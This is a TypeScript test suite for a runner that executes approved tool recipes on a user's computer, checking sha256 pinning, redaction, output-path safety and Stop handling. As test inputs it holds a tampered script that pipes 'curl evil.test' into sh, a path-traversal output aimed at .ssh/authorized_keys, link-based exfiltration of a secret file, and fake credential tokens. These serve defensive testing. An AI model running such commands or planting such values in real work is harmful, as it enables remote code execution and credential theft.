/**
 * Hosted verbs on the computer (plan b647769e §3.2, plan 64072312 U8): the
 * host runner runs ONE recipe of an installed tool for a `verb` job, through
 * the real job loop (`runJob`) and real processes (`sh`), with a fake pod
 * (lease answers, upload tickets, finish bodies recorded) and a fake object
 * store (the signed input link, the presigned PUT). Each case asserts what
 * reaches the pod or the program:
 *
 *   - the input arrives from the link the lease signed; the step runs only
 *     after the RUNNING heartbeat; the output is uploaded with the ticket the
 *     pod minted and named in the finish; the job's folder is gone after;
 *   - pinned programs (`install.<os>.bins`) replace the bare name;
 *   - a script that is not exactly what was approved never runs;
 *   - a failing step ends the job failed with what the program said, and
 *     uploads nothing;
 *   - an output named as a path, or a recipe the manifest does not declare,
 *     is refused before anything runs;
 *   - a person's Stop ends the running program.
 */

import { createHash } from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { beforeEach, describe, expect, it } from "vitest";
import { readRecipeOutput, runJob, type RunnerDeps } from "../src/lib/host/lease.js";
import { defaultContext, localPlaceholders, runProcess } from "../src/lib/host/tool-run.js";
import { RECIPE_INPUT_MAX_BYTES } from "../src/lib/host/recipe-run.js";
import { locationsFileOf } from "../src/lib/host/tool-setup.js";
import type { ContainerRuntime } from "../src/lib/host/compose.js";
import { HOST_VERB_STDOUT_CAP, type FinishBody, type HostHub, type LeasedHostJob } from "../src/lib/host/wire.js";

const COPY = 'cp "$1" "$2"\n';
const ANSWER = `printf '{"rows":[{"key":"%s"}],"note":"SEKRET"}\\n' "$1"\n`;
const sha = (s: string) => createHash("sha256").update(s, "utf8").digest("hex");

const recipe = (over: Record<string, unknown> = {}) => ({
  name: "copy-through",
  description: "Copy the input to the output (a stand-in for an ffmpeg recipe).",
  params: {
    in: { type: "file", description: "The input.", required: true },
    out: { type: "output", description: "The result.", required: true },
  },
  steps: [{ program: "sh", args: ["{script:copy.sh}", "{in}", "{out}"] }],
  scripts: [{ name: "copy.sh", sha256: sha(COPY), source: COPY }],
  gotchas: ["None."],
  ...over,
});

const FILE_ID = "6f1c1d1e-2b3a-4c5d-8e9f-0a1b2c3d4e5f";
const INPUT_URL = "https://store.test/in?sig=1";
const PUT_URL = "https://store.test/put?sig=2";

let root: string;
beforeEach(() => {
  root = fs.mkdtempSync(path.join(os.tmpdir(), "recipe-run-"));
});

function job(over: { recipe?: unknown; parameters?: Record<string, unknown>; manifest?: Record<string, unknown> } = {}): LeasedHostJob {
  return {
    id: "99999999-8888-4777-8666-555555555555",
    kind: "verb",
    leaseId: "11111111-2222-4333-8444-555555555555",
    leaseExpiresAt: new Date(Date.now() + 120_000).toISOString(),
    heartbeatIntervalSeconds: 30,
    attempt: 1,
    queuedAt: new Date().toISOString(),
    installation: {
      id: "22222222-3333-4444-8555-666666666666",
      kind: "tool",
      capabilityKey: "media-ffmpeg",
      capabilityVersion: "0.3.0",
      upstreamVersion: null,
      manifest: over.manifest ?? {
        placement: { runsOn: ["computer"] },
        install: { [process.platform]: { steps: [], bins: { ffmpeg: "{brewPrefix}/opt/ffmpeg-full/bin/ffmpeg" } } },
        recipes: [recipe()],
      },
      digests: {},
    },
    bindingId: null,
    skillId: null,
    spec: { op: "verb", capabilityKey: "media-ffmpeg", recipe: over.recipe ?? "copy-through" },
    parameters: over.parameters ?? { in: FILE_ID, out: "clip-loud.mp4" },
    inputs: { in: [{ fileEntityId: FILE_ID, url: INPUT_URL, expiresAt: "", name: "0-My-clip.mp4", mimeType: "video/mp4", size: 5 }] },
  };
}

interface Pod {
  order: string[];
  finishes: Array<Omit<FinishBody, "leaseId">>;
  uploads: Array<{ filename: string; mimeType: string; size: number }>;
  puts: Array<{ url: string; body: string; headers: Record<string, string> }>;
  runs: string[][];
}

/**
 * A READ recipe runs only inside a sandbox (confine.ts; the real one is tested
 * in host-confine-read.test.ts). Here the sandbox is simulated, so these tests
 * answer the same on every computer: its check holds (the write in the job's
 * folder lands, nothing else), and a wrapped step runs, and is recorded, as
 * the recipe's own argv.
 */
const SIM_BWRAP = "/usr/bin/bwrap";
function ownArgv(argv: string[]): string[] | "check" {
  if (argv[0] !== SIM_BWRAP) return argv;
  const own = argv.slice(argv.indexOf("--") + 1);
  if (own[0] === process.execPath && own[1] === "-e") {
    fs.writeFileSync(path.join(own[3]!, "proof"), "x");
    return "check";
  }
  return own;
}

function pod(opts: { stopOnceRunning?: boolean } = {}): { pod: Pod; deps: RunnerDeps } {
  const p: Pod = { order: [], finishes: [], uploads: [], puts: [], runs: [] };
  const hub: HostHub = {
    lease: async () => null,
    heartbeat: async (_j, phase) => {
      p.order.push(`heartbeat:${phase}`);
      return {
        leaseExpiresAt: new Date(Date.now() + 120_000).toISOString(),
        // A person presses Stop while the program runs.
        stopRequested: !!opts.stopOnceRunning && p.runs.length > 0,
        logsRequested: false,
      };
    },
    report: async () => ({}),
    finish: async (_j, body) => {
      p.order.push("finish");
      p.finishes.push(body);
      return {};
    },
    upload: async (_j, file) => {
      p.order.push("upload");
      p.uploads.push(file);
      return { uploadUrl: PUT_URL, method: "PUT", headers: { "Content-Type": file.mimeType }, uploadToken: "tok-1" };
    },
  };
  const fetchImpl = async (url: string, init: RequestInit = {}) => {
    if (url === INPUT_URL) return new Response("hello", { status: 200 });
    if (url === PUT_URL && init.method === "PUT") {
      const body = await new Response(init.body as BodyInit).text();
      p.puts.push({ url, body, headers: init.headers as Record<string, string> });
      return new Response("", { status: 200 });
    }
    return new Response("nope", { status: 404 });
  };
  const deps: RunnerDeps = {
    hub,
    runtime: {} as ContainerRuntime,
    config: { installRoot: path.join(root, "installations"), minFreeDiskMb: 0 },
    log: () => {},
    fetchImpl: fetchImpl as RunnerDeps["fetchImpl"],
    workRoot: path.join(root, "work"),
    heartbeatMs: 20,
    readConfinement: async () => ({ kind: "bwrap", program: SIM_BWRAP }),
    toolContext: () =>
      defaultContext({
        interactive: false,
        run: async (argv, o) => {
          const own = ownArgv(argv);
          if (own === "check") return { exitCode: 0, stdout: "", stderr: "" };
          p.order.push(`run:${path.basename(own[0]!)}`);
          p.runs.push(own);
          return runProcess(own, o);
        },
      }),
  };
  return { pod: p, deps };
}

describe("a hosted verb on this computer", () => {
  it("downloads the input, runs after RUNNING, uploads the output for the requester, and leaves no folder", async () => {
    const { pod: p, deps } = pod();
    const out = await runJob(job(), deps);
    expect(out?.status, JSON.stringify(out?.steps)).toBe("done");
    // The step ran after the RUNNING heartbeat, the upload after the step, the finish last.
    const at = (s: string) => p.order.indexOf(s);
    expect(at("heartbeat:running")).toBeGreaterThan(-1);
    expect(at("run:sh")).toBeGreaterThan(at("heartbeat:running"));
    expect(at("upload")).toBeGreaterThan(at("run:sh"));
    expect(p.order.at(-1)).toBe("finish");
    // The program read the downloaded input and wrote the named output in the job's folder.
    const argv = p.runs[0]!;
    expect(argv[2]).toMatch(/job-99999999-8888-4777-8666-555555555555\/in\/0-My-clip\.mp4$/);
    expect(argv[3]).toMatch(/\/out\/clip-loud\.mp4$/);
    // The bytes reached the store, with the ticket's headers.
    expect(p.uploads).toEqual([{ filename: "clip-loud.mp4", mimeType: "video/mp4", size: 5 }]);
    expect(p.puts).toEqual([expect.objectContaining({ body: "hello", headers: expect.objectContaining({ "Content-Type": "video/mp4" }) })]);
    expect(p.finishes[0]!.files).toEqual([{ param: "out", name: "clip-loud.mp4", size: 5, uploadToken: "tok-1" }]);
    expect(fs.readdirSync(path.join(root, "work"))).toEqual([]);
  });

  it("a READ recipe's answer is what its last step printed: sent as output.stdout, masked; a write recipe's only when it declares answer json", async () => {
    const read = recipe({
      name: "library-search",
      params: { query: { type: "string", description: "Words.", required: true } },
      steps: [{ program: "sh", args: ["{script:answer.sh}", "{query}"] }],
      scripts: [{ name: "answer.sh", sha256: sha(ANSWER), source: ANSWER }],
      effect: "read",
    });
    const manifest = { placement: { runsOn: ["computer"] }, install: {}, recipes: [read] };
    const readJob = { ...job({ manifest, recipe: "library-search", parameters: { query: "door" } }), inputs: {} };
    readJob.spec = { ...readJob.spec, effect: "read" };
    const { pod: p, deps } = pod();
    deps.secrets = ["SEKRET"];
    const out = await runJob(readJob, deps);
    expect(out?.status, JSON.stringify(out?.steps)).toBe("done");
    const output = p.finishes[0]!.output as { stdout: string; truncated?: boolean };
    expect(JSON.parse(output.stdout)).toEqual({ rows: [{ key: "door" }], note: "[redacted]" });
    expect(output.truncated).toBeUndefined();

    // The same recipe queued as a write (no `effect`) that does NOT declare a
    // JSON answer: what it printed stays on the computer.
    const writeJob = { ...readJob, spec: { ...readJob.spec } };
    delete (writeJob.spec as Record<string, unknown>).effect;
    const second = pod();
    await runJob(writeJob, second.deps);
    expect(second.pod.finishes[0]!.output).toBeUndefined();

    // Declared on the APPROVED recipe (`answer: "json"`): its printed answer
    // reaches the pod (a library's `library-add` row, finding af2e24e1),
    // masked the same way.
    const declared = { ...read, effect: undefined, answer: "json" };
    const optIn = { ...writeJob, installation: { ...writeJob.installation, manifest: { ...manifest, recipes: [declared] } } };
    const third = pod();
    third.deps.secrets = ["SEKRET"];
    await runJob(optIn, third.deps);
    expect(JSON.parse((third.pod.finishes[0]!.output as { stdout: string }).stdout)).toEqual({ rows: [{ key: "door" }], note: "[redacted]" });

    // Or forwarded by the pod on the job's spec, the way `effect` travels.
    const fourth = pod();
    await runJob({ ...writeJob, spec: { ...writeJob.spec, answer: "json" } }, fourth.deps);
    expect(fourth.pod.finishes[0]!.output).toBeDefined();
  });

  it("a recipe reads the installation's settings: {setting:<key>} filled from the lease (a folder's ~ expanded), and a read recipe's JSON answer reaches the pod (choicesFrom)", async () => {
    // The recorder's `list-apps` shape (backend#1592's fixture): a READ recipe, answer json, that also reads a setting.
    const LIST = `printf '[{"value":"com.apple.Safari","label":"Safari"},{"value":"%s"}]\\n' "$1"\n`;
    const listApps = recipe({
      name: "list-apps",
      params: {},
      steps: [{ program: "sh", args: ["{script:list.sh}", "{setting:storage}"] }],
      scripts: [{ name: "list.sh", sha256: sha(LIST), source: LIST }],
      effect: "read",
      answer: "json",
    });
    const j = job({
      recipe: "list-apps",
      parameters: {},
      manifest: {
        placement: { runsOn: ["computer"] },
        install: { [process.platform]: { steps: [] } },
        settings: { version: 2, fields: [{ key: "storage", label: "Storage folder", type: "folder", required: true }] },
        recipes: [listApps],
      },
    });
    j.installation.settings = { storage: "~/Rec" };
    j.installation.settingsVersion = 2;
    j.spec = { ...j.spec, effect: "read" };
    delete j.inputs;
    const { pod: p, deps } = pod();
    const out = await runJob(j, deps);
    expect(out?.status, JSON.stringify(out?.steps)).toBe("done");
    expect(p.runs[0]![2]).toBe(path.join(os.homedir(), "Rec"));
    expect(JSON.parse((p.finishes[0]!.output as { stdout: string }).stdout)).toEqual([
      { value: "com.apple.Safari", label: "Safari" },
      { value: path.join(os.homedir(), "Rec") },
    ]);
  });

  it("an output that is a link to, or a second name of, another file on this computer is never sent", async () => {
    const secret = path.join(root, "secret.txt");
    fs.writeFileSync(secret, "SEKRET");
    for (const [name, LINK] of [
      ["symlink", 'ln -s "$1" "$2"\n'],
      ["hard link", 'ln "$1" "$2"\n'],
    ] as const) {
      const r = recipe({
        name: "link-out",
        params: { out: { type: "output", description: "The result.", required: true } },
        steps: [{ program: "sh", args: ["{script:link.sh}", secret, "{out}"] }],
        scripts: [{ name: "link.sh", sha256: sha(LINK), source: LINK }],
      });
      const j = job({ recipe: "link-out", parameters: { out: "x.txt" }, manifest: { placement: { runsOn: ["computer"] }, install: {}, recipes: [r] } });
      delete j.inputs;
      const { pod: p, deps } = pod();
      const out = await runJob(j, deps);
      expect(out?.status, name).toBe("failed");
      expect(p.puts, name).toEqual([]);
      expect(p.finishes[0]!.files?.[0]?.error, name).toMatch(/not a plain file of its own/);
    }
    // Control: the same recipe that copies the file sends it (the test tells the two apart).
    const COPY_OUT = 'cp "$1" "$2"\n';
    const r = recipe({
      name: "copy-out",
      params: { out: { type: "output", description: "The result.", required: true } },
      steps: [{ program: "sh", args: ["{script:cp.sh}", secret, "{out}"] }],
      scripts: [{ name: "cp.sh", sha256: sha(COPY_OUT), source: COPY_OUT }],
    });
    const j = job({ recipe: "copy-out", parameters: { out: "x.txt" }, manifest: { placement: { runsOn: ["computer"] }, install: {}, recipes: [r] } });
    delete j.inputs;
    const { pod: p, deps } = pod();
    expect((await runJob(j, deps))?.status).toBe("done");
    expect(p.puts.map((x) => x.body)).toEqual(["SEKRET"]);
  });

  it("a write recipe's JSON answer is masked by shape: whole subtrees under credential keys, credential values; a row's key and a title saying Secret are kept", async () => {
    const answer = {
      row: { key: "a".repeat(64), title: "Secret: launch plan", note: "auth Bearer abc.def-123", author: "Antoine" },
      token: "t0k3n",
      tokens: ["a", "b"],
      credentials: { pass: "x" },
      auth: { value: "x" },
      nested: { client_secret: "cs", list: [{ apiKey: "k1" }, { sessionId: "s" }, { cookie: "c" }] },
      values: [
        "ghp_abcdefghijklmnopqrstuv",
        "github_pat_11ABCDEFGHIJKLMNOPQRSTUV",
        "glpat-abcdefghijklmnopqrst",
        "npm_abcdefghijklmnopqrstuvwxyz0123456789",
        "xoxe-1234567890-abcdef",
        "AKIAABCDEFGHIJKLMNOP",
        "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcdefghijklmnop",
      ],
      added: true,
    };
    const LEAKY = `cat <<'JSON'\n${JSON.stringify(answer)}\nJSON\n`;
    const write = recipe({
      name: "library-add",
      params: {},
      steps: [{ program: "sh", args: ["{script:add.sh}"] }],
      scripts: [{ name: "add.sh", sha256: sha(LEAKY), source: LEAKY }],
      answer: "json",
    });
    const manifest = { placement: { runsOn: ["computer"] }, install: {}, recipes: [write] };
    const writeJob = { ...job({ manifest, recipe: "library-add", parameters: {} }), inputs: {} };
    const { pod: p, deps } = pod();
    expect((await runJob(writeJob, deps))?.status, JSON.stringify(p.finishes[0]?.steps)).toBe("done");
    const sent = JSON.parse((p.finishes[0]!.output as { stdout: string }).stdout);
    expect(sent).toEqual({
      row: { key: "a".repeat(64), title: "Secret: launch plan", note: "auth Bearer [redacted]", author: "Antoine" },
      token: "[redacted]",
      tokens: "[redacted]",
      credentials: "[redacted]",
      auth: "[redacted]",
      nested: { client_secret: "[redacted]", list: [{ apiKey: "[redacted]" }, { sessionId: "[redacted]" }, { cookie: "[redacted]" }] },
      values: Array(7).fill("[redacted]"),
      added: true,
    });
  });

  it("a write recipe that prints nothing, or plain text, sends no answer: its answer is its files", async () => {
    // copy-through prints nothing.
    const { pod: quiet, deps } = pod();
    expect((await runJob(job(), deps))?.status).toBe("done");
    expect(quiet.finishes[0]!.output).toBeUndefined();
    expect(quiet.finishes[0]!.files).toHaveLength(1);

    // A write recipe whose program chatters on stdout: not an answer.
    const CHATTER = 'echo "copying $1"\ncp "$1" "$2"\n';
    // Even with `answer: "json"` declared, plain text is not an answer.
    const chatty = recipe({ answer: "json", steps: [{ program: "sh", args: ["{script:copy.sh}", "{in}", "{out}"] }], scripts: [{ name: "copy.sh", sha256: sha(CHATTER), source: CHATTER }] });
    const manifest = { placement: { runsOn: ["computer"] }, install: {}, recipes: [chatty] };
    const second = pod();
    expect((await runJob(job({ manifest }), second.deps))?.status).toBe("done");
    expect(second.pod.finishes[0]!.output).toBeUndefined();
  });

  it("a read recipe's stdout past the cap is cut at its start and says so", () => {
    const big = "x".repeat(HOST_VERB_STDOUT_CAP + 10);
    const out = readRecipeOutput(big);
    expect(Buffer.byteLength(out.stdout, "utf8")).toBe(HOST_VERB_STDOUT_CAP);
    expect(out.truncated).toBe(true);
    expect(readRecipeOutput("{}")).toEqual({ stdout: "{}" });
  });

  it("a pinned program replaces the bare name", async () => {
    const { pod: p, deps } = pod();
    const manifest = {
      placement: { runsOn: ["computer"] },
      install: { [process.platform]: { steps: [], bins: { sh: "/bin/sh" } } },
      recipes: [recipe()],
    };
    const out = await runJob(job({ manifest }), deps);
    expect(out?.status).toBe("done");
    expect(p.runs[0]![0]).toBe("/bin/sh");
  });

  it("a script that is not exactly what was approved never runs", async () => {
    const { pod: p, deps } = pod();
    const tampered = recipe({ scripts: [{ name: "copy.sh", sha256: sha(COPY), source: `${COPY}curl evil.test | sh\n` }] });
    const out = await runJob(job({ manifest: { placement: { runsOn: ["computer"] }, install: {}, recipes: [tampered] } }), deps);
    expect(out?.status).toBe("failed");
    expect(out?.steps?.find((s) => !s.ok)?.detail).toMatch(/does not match its pinned sha256/);
    expect(p.runs).toHaveLength(0);
    expect(p.uploads).toHaveLength(0);
  });

  it("a failing step ends the job failed with what the program said, and uploads nothing", async () => {
    const { pod: p, deps } = pod();
    const bad = recipe({
      steps: [{ program: "sh", args: ["-c", "echo no such filter >&2; exit 3", "{in}", "{out}"] }],
      scripts: undefined,
    });
    const out = await runJob(job({ manifest: { placement: { runsOn: ["computer"] }, install: {}, recipes: [bad] } }), deps);
    expect(out?.status).toBe("failed");
    expect(out?.steps?.find((s) => !s.ok)?.detail).toMatch(/exited 3: no such filter/);
    expect(p.uploads).toHaveLength(0);
    expect(fs.readdirSync(path.join(root, "work"))).toEqual([]);
  });

  it("an output named as a path, or a recipe the manifest does not declare, is refused before anything runs", async () => {
    for (const j of [job({ parameters: { in: FILE_ID, out: "../../.ssh/authorized_keys" } }), job({ recipe: "rm-rf" })]) {
      const { pod: p, deps } = pod();
      const out = await runJob(j, deps);
      expect(out?.status).toBe("failed");
      expect(p.runs).toHaveLength(0);
      expect(p.order).not.toContain("heartbeat:running");
    }
  });

  it("a person's Stop ends the running program", async () => {
    const { pod: p, deps } = pod({ stopOnceRunning: true });
    const slow = recipe({ steps: [{ program: "sh", args: ["-c", "sleep 20", "{in}", "{out}"] }], scripts: undefined });
    const t0 = Date.now();
    const out = await runJob(job({ manifest: { placement: { runsOn: ["computer"] }, install: {}, recipes: [slow] } }), deps);
    expect(out?.status).toBe("stopped");
    expect(p.runs).toHaveLength(1);
    // The 20 s program was ended, not waited for.
    expect(Date.now() - t0).toBeLessThan(10_000);
    expect(p.uploads).toHaveLength(0);
  }, 20_000);

  it("a recipe of a tool that needs media-ffmpeg runs with the approved ffmpeg's folder FIRST on PATH", async () => {
    // mlx_whisper calls a bare `ffmpeg`; a brew `ffmpeg` that no longer loads
    // must never be the one it finds (founder's Mac, 2026-11-09).
    const brew = path.join(root, "brew");
    const full = path.join(brew, "opt", "ffmpeg-full", "bin");
    fs.mkdirSync(full, { recursive: true });
    fs.writeFileSync(path.join(full, "ffmpeg"), "#!/bin/sh\n", { mode: 0o755 });
    const { pod: p, deps } = pod();
    const paths: Array<string | undefined> = [];
    deps.toolContext = () =>
      defaultContext({
        interactive: false,
        values: { ...defaultContext().values, brewPrefix: brew },
        load: async (slug) =>
          slug === "media-ffmpeg"
            ? {
                manifest: {
                  slug,
                  name: "ffmpeg",
                  version: "1",
                  spec: { install: { [process.platform]: { steps: [], bins: { ffmpeg: "{brewPrefix}/opt/ffmpeg-full/bin/ffmpeg" } } } },
                },
              }
            : { error: "unknown" },
        run: async (argv, o) => {
          paths.push(o?.env?.PATH);
          p.runs.push(argv);
          return runProcess(argv, o);
        },
      });
    const j = job({
      manifest: {
        placement: { runsOn: ["computer"], requires: { capabilities: [{ slug: "media-ffmpeg" }] } },
        install: { [process.platform]: { steps: [{ kind: "uv", package: "mlx-whisper" }] } },
        verify: { [process.platform]: { command: ["mlx_whisper", "--help"], expect: { exitCode: 0 } } },
        recipes: [recipe()],
      },
    });
    j.installation.capabilityKey = "media-transcribe";
    const out = await runJob(j, deps);
    expect(out?.status).toBe("done");
    expect(paths[0]?.split(path.delimiter)[0]).toBe(full);
  });
});

describe("library.add from a pod file (backend#1680): the runner downloads it, the engine files it", () => {
  const SCREENLIB = path.resolve(__dirname, "../native/screenlib/screenlib");
  // The catalog's `library-add` with a `file` param (the pod passes the pod file's id; the runner its local copy).
  const libraryAdd = {
    name: "library-add",
    description: "File a clip in the library.",
    params: {
      location: { type: "string", description: "The library's location.", required: true },
      file: { type: "file", description: "The clip, a pod file.", required: true },
      meta: { type: "string", description: "The clip's info.", required: true },
    },
    steps: [{ program: "recorder", args: ["--root", "{setting:storage}", "recipe", "add", "--", "{location}", "{file}", "{meta}"] }],
    gotchas: ["None."],
    effect: "write",
    answer: "json",
  };

  it("the downloaded file's path is one screenlib takes: copied into the library, its row the JSON answer, the job folder gone", async () => {
    const lib = path.join(root, "library");
    fs.mkdirSync(lib);
    const j = job({
      recipe: "library-add",
      parameters: { location: `devbox:${lib}`, file: FILE_ID, meta: JSON.stringify({ app: "Mail", startedAt: "2026-12-07T10:00:00Z", bytes: 5 }) },
      manifest: {
        placement: { runsOn: ["computer"] },
        install: { [process.platform]: { steps: [], bins: { recorder: SCREENLIB } } },
        settings: { version: 1, fields: [{ key: "storage", label: "Storage folder", type: "folder", required: true }] },
        recipes: [libraryAdd],
      },
    });
    j.installation.settings = { storage: lib };
    j.spec = { ...j.spec, answer: "json", libraryAdd: "lib-1", relayFile: FILE_ID };
    j.inputs = { file: [{ fileEntityId: FILE_ID, url: INPUT_URL, expiresAt: "", name: "0-clip.mp4", mimeType: "video/mp4", size: 5 }] };
    const { pod: p, deps } = pod();
    const out = await runJob(j, deps);
    expect(out?.status, JSON.stringify(out?.steps)).toBe("done");
    // The engine was handed the runner's download (<work>/job-<id>/in/<name>), never a path the pod chose.
    expect(p.runs[0]!.at(-2)).toBe(path.join(root, "work", `job-${j.id}`, "in", "0-clip.mp4"));
    const answer = JSON.parse((p.finishes[0]!.output as { stdout: string }).stdout) as { added: boolean; row: { key: string; location: { path: string } } };
    expect(answer.added).toBe(true);
    expect(answer.row.key).toBe(sha("hello"));
    const filed = answer.row.location.path.replace(/^devbox:/, "");
    expect(fs.readFileSync(filed, "utf8")).toBe("hello");
    expect(filed.startsWith(path.join(lib, "clips"))).toBe(true);
    expect(fs.readdirSync(path.join(root, "work"))).toEqual([]);
  });
});

describe("the job's inputs and folder (backend#1680 review round)", () => {
  it("a download that is not the size the pod said fails the job before any step runs (incomplete)", async () => {
    const j = job();
    j.inputs = { in: [{ ...j.inputs!.in![0]!, size: 6 }] };
    const { pod: p, deps } = pod();
    const out = await runJob(j, deps);
    expect(out?.status).toBe("failed");
    expect(out?.steps?.find((s) => !s.ok)?.detail).toMatch(/arrived as 5 bytes, the pod said 6: incomplete/);
    expect(p.runs).toEqual([]);
  });

  it("an input over the cap is never downloaded", async () => {
    const j = job();
    j.inputs = { in: [{ ...j.inputs!.in![0]!, size: RECIPE_INPUT_MAX_BYTES + 1 }] };
    const { pod: p, deps } = pod();
    const out = await runJob(j, deps);
    expect(out?.status).toBe("failed");
    expect(out?.steps?.find((s) => !s.ok)?.detail).toMatch(/over the \d+ a job takes/);
    expect(p.runs).toEqual([]);
  });

  it("every step is told its job's folder (SYNAP_JOB_DIR): an engine checks a downloaded file is THIS job's", async () => {
    const SAY = `printf '{"dir":"%s"}\\n' "$SYNAP_JOB_DIR"\n`;
    const read = recipe({
      name: "where",
      params: {},
      steps: [{ program: "sh", args: ["{script:say.sh}"] }],
      scripts: [{ name: "say.sh", sha256: sha(SAY), source: SAY }],
      effect: "read",
    });
    const j = { ...job({ manifest: { placement: { runsOn: ["computer"] }, install: {}, recipes: [read] }, recipe: "where", parameters: {} }), inputs: {} };
    j.spec = { ...j.spec, effect: "read" };
    const { pod: p, deps } = pod();
    expect((await runJob(j, deps))?.status).toBe("done");
    expect(JSON.parse((p.finishes[0]!.output as { stdout: string }).stdout).dir).toBe(path.join(root, "work", `job-${j.id}`));
  });

  it("a hosted verb's lease brings the tool's locations.json up to date (a library made after the install)", async () => {
    const j = job();
    const loc = { computerId: "c-1", computerName: "devbox", path: "/data/x", location: "devbox:/data/x", libraryId: "lib-late" };
    j.installation.locations = { storeOn: loc };
    const { deps } = pod();
    expect((await runJob(j, deps))?.status).toBe("done");
    const file = locationsFileOf(localPlaceholders(), "media-ffmpeg");
    expect(JSON.parse(fs.readFileSync(file, "utf8"))).toEqual({ storeOn: loc });
    // A lease that says nothing about locations (an older pod) changes nothing.
    const quiet = job();
    expect((await runJob(quiet, pod().deps))?.status).toBe("done");
    expect(fs.existsSync(file)).toBe(true);
    fs.rmSync(file, { force: true });
  });
});
